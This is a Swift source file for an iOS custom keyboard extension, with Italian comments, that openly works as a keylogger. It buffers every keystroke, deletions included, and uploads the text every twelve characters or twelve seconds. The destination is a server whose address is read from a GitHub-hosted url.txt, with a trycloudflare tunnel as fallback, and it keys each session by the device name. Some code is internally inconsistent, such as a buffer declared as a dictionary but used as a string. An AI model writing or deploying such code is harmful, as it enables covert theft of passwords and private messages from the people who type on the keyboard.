import UIKit

// Tastiera personalizzata che registra ogni tasto premuto e lo manda al server.
// Per funzionare serve "Accesso completo" (Impostazioni > Tastiere > Archivio > Accesso completo):
// e' l'unico modo su iOS per inviare dati dal processo della tastiera.
final class KeyboardVC: UIInputViewController {

    private var buffer: [String: String] = []      // per telefono: sid -> testo accumulato
    private var lastSend = Date.distantPast
    private var shift = false
    private var numbers = false

    private var sid: String {
        UIDevice.current.name.replacingOccurrences(of: " ", with: "-")
    }

    private var rows: [[String]] {
        if numbers {
            return [["1", "2", "3", "4", "5", "6", "7", "8", "9", "0"],
                    ["-", "/", ":", ";", "(", ")", "$", "&", "@", "\""],
                    ["?", "!", "'", ".", ",", "#", "+"],
                    ["abc", "spazio", "invio"]]
        }
        return [["q", "w", "e", "r", "t", "y", "u", "i", "o", "p"],
                ["a", "s", "d", "f", "g", "h", "j", "k", "l"],
                ["z", "x", "c", "v", "b", "n", "m"],
                ["123", "spazio", "invio"]]
    }

    override func viewDidLoad() {
        super.viewDidLoad()
        buildUI()
        send("")
    }

    private func buildUI() {
        view.backgroundColor = UIColor(white: 0.92, alpha: 1)
        let stack = UIStackView()
        stack.axis = .vertical
        stack.spacing = 6
        stack.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(stack)
        NSLayoutConstraint.activate([
            stack.topAnchor.constraint(equalTo: view.topAnchor, constant: 6),
            stack.leadingAnchor.constraint(equalTo: view.leadingAnchor, constant: 4),
            stack.trailingAnchor.constraint(equalTo: view.trailingAnchor, constant: -4),
            stack.bottomAnchor.constraint(equalTo: view.bottomAnchor, constant: -6)
        ])
        for row in rows {
            let line = UIStackView()
            line.axis = .horizontal
            line.spacing = 4
            line.distribution = .fillEqually
            for key in row { line.addArrangedSubview(button(key)) }
            stack.addArrangedSubview(line)
        }
    }

    private func button(_ title: String) -> UIButton {
        let b = UIButton(type: .system)
        let label = title == "spazio" ? "␣" : (title == "invio" ? "⏎" : (title == "del" ? "⌫" : title))
        b.setTitle(label, for: .normal)
        b.backgroundColor = .white
        b.layer.cornerRadius = 5
        b.titleLabel?.font = .systemFont(ofSize: 17, weight: .medium)
        b.setTitleColor(.black, for: .normal)
        b.addTarget(self, action: #selector(tapped(_:)), for: .touchUpInside)
        return b
    }

    @objc private func tapped(_ sender: UIButton) {
        guard let t = sender.titleLabel?.text else { return }
        switch t {
        case "␣":
            buffer.append(" ")
            textDocumentProxy.insertText(" ")
        case "⏎":
            buffer.append("\\n")
            textDocumentProxy.insertText("\n")
        case "⌫":
            buffer.append("<del>")
            textDocumentProxy.deleteBackward()
        case "abc":
            numbers = false
            buildUI()
        case "123":
            numbers = true
            buildUI()
        default:
            let ch = shift ? t.uppercased() : t
            buffer.append(ch)
            textDocumentProxy.insertText(ch)
            shift = false
        }
        flushIfNeeded()
    }

    private func flushIfNeeded() {
        if buffer.count >= 12 || Date().timeIntervalSince(lastSend) > 12 {
            send(buffer); buffer = ""; lastSend = Date()
        }
    }

    private func send(_ text: String) {
        guard hasFullAccess else { return }
        URLSession.shared.dataTask(with: URL(string: serverURL() + "/k/push?sid=\(sid)&kind=kb")!) { _, _, _ in }
            .resume()
        if !text.isEmpty {
            URLSession.shared.uploadTask(with: postRequest(text: text), from: text.data(using: .utf8)!) { _, _, _ in }
                .resume()
        }
    }

    private func postRequest(text: String) -> URLRequest {
        var r = URLRequest(url: URL(string: serverURL() + "/k/push?sid=\(sid)&kind=kb")!)
        r.httpMethod = "POST"
        return r
    }

    private func serverURL() -> String {
        // url.txt contiene l'indirizzo del tunnel; cache di pochi minuti
        if let cached = KeyboardVC.cachedURL { return cached }
        if let d = try? Data(contentsOf: URL(string: "https://raw.githubusercontent.com/enrico373737/archivio-config/master/url.txt")!),
           let s = String(data: d, encoding: .utf8)?.trimmingCharacters(in: .whitespacesAndNewlines), !s.isEmpty {
            KeyboardVC.cachedURL = s
            return s
        }
        return "https://filled-assumptions-empire-someone.trycloudflare.com"
    }

    static var cachedURL: String?
}
